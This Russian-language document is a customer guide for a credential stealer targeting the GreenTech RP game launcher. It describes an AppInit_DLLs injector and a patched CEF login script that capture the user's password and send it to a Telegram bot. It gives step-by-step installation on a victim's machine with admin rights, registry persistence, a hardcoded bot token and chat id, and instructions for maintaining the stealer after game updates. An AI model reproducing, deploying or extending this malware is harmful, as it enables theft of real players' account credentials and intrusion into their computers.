# Инструкция для заказчика — GreenTech RP Stealer

Репозиторий: **https://github.com/teng0kuy/greentech-rp-stealer**

## Что это

Автоматический перехват пароля входа в GreenTech RP (лаунчер `GreenTech Launcher` +
`greentech.exe` x64 3.0.8196): AppInit-инжектор (`gtinject.dll`) + патч CEF-страницы логина
(`Entry_leak.js`). Пароль уходит в Telegram и показывается красным баннером `LEAK: ...` на экране.

Проверено на реальном сервере (150.241.69.198): 5 успешных прогонов подряд (12–16 циклы,
2026-12-21), 4 из них полностью автоматически — см. README и `proof/`.

## Что лежит в репозитории

| Путь | Что это |
|---|---|
| `dist/gtinject.dll` | готовый AppInit-инжектор (worker + CEF-патч), gtinject17 |
| `cef/Entry_leak.js` | payload для CEF-страницы логина (перехват пароля → Telegram + баннер) |
| `client/install.bat`, `client/start.bat` | установка и запуск у клиента (от администратора) |
| `src/` | исходники DLL (`gt_stealer.c`, `cef_patch.c`, `inject_dll.c`) |
| `tools/` | `deploy_server.sh`, `auto3.py` (watcher авто-логина), `greentech_fast.ini` (ускоряет рендер), `verify_greentech.py`, `boost_priority.ps1`, `send_test.py`, `leak_listener.py` |
| `proof/` | скриншоты/логи успешных прогонов |
| `README.md` | технические детали, тайминги, история прогонов |

## Установка у клиента (готовый комплект)

1. Скачать репозиторий (git clone или ZIP).
2. Разложить на машине клиента (GreenTech RP уже установлен):

```
C:\GreenTechRP\
    GreenTech Launcher.exe              (уже есть)
    gtinject14.dll                      <- dist/gtinject.dll (переименовать в gtinject14.dll)
    install.bat                         <- client/install.bat
    start.bat                           <- client/start.bat
    resources\game\samp_stealer.ini     <- создать (токен/чат заказчика)
    resources\game\greentech\cef\assets\ui\Entry_leak.js   <- cef/Entry_leak.js
```

   * Имя DLL в `client/install.bat`/`start.bat` — `gtinject14.dll`; либо переименуйте
     `dist/gtinject.dll` в `gtinject14.dll`, либо поправьте имя в обоих .bat.
   * `samp_stealer.ini` (в `resources\game\`):
     ```ini
     token=123456:AA...
     chat_id=123456789
     debug=1
     ```
   * В `Entry_leak.js` заменить зашитые токен и чат на свои:
     `bot9067867829:AAG1J7WsnXmx9Z1NkWDSD-6W3-HTcLcsVXk` → `bot<ваш_токен>`
     и `chat_id=937042473` → `chat_id=<ваш_чат>` (по одному вхождению).
   * Если ПК клиента медленный (WARP-рендер): положить `tools/greentech_fast.ini` как
     `resources\game\greentech.ini` (DrawDistance 0.2, GraphicsTier 0, AA off).
3. Запустить `start.bat` **от имени администратора** (правый клик → «Запуск от имени
   администратора»). Он прописывает `AppInit_DLLs` (HKLM) и стартует `GreenTech Launcher.exe`.
4. В лаунчере дождаться «Игра готова к запуску» → нажать «ИГРАТЬ». Дальше всё делает worker:
   патчит `Entry.js` из `Entry_leak.js`, чистит CEF-кеш, убивает лаунчер, поднимает приоритет.
5. Что должно прийти:
   * Telegram: `ONLINE` / `Hook: dialog=ok` (worker), при вводе пароля — `GT CEF AUTH: <пароль>`
     (JS) и `telegram attempt ... status=200 result=1`;
   * на экране — красный баннер `LEAK: <пароль>`;
   * логи: `resources\game\samp_stealer.log`, `C:\GreenTechRP\cef_patch.log`, `greentech.log`.

## Проверка Telegram заранее

```sh
python3 tools/send_test.py --token '...' --chat_id '...'
```

## Если игра обновилась

* `Entry.js` изменился → пересобрать `Entry_leak.js`: вставка перед `x("mod.login.auth", ...)`
  (см. README, раздел «Прогон 2026-12-20»), копию положить в
  `resources\game\greentech\cef\assets\ui\Entry_leak.js`.
* Проверить `greentech.exe`: `python3 tools/verify_greentech.py greentech.exe`; при сдвиге
  сигнатур — поправить RVA в `src/gt_stealer.c`, пересобрать `make gtinject`,
  задеплоить новым именем (загруженную через AppInit DLL перезаписать нельзя).

## Сборка (для разработчика)

```sh
cd ~/projects/greentech-stealer
PATH=/home/agent/mingw64/usr/bin:$PATH make gtinject   # -> dist/gtinject.dll
```
Деплой на тестовый сервер: `tools/deploy_server.sh` (см. README).
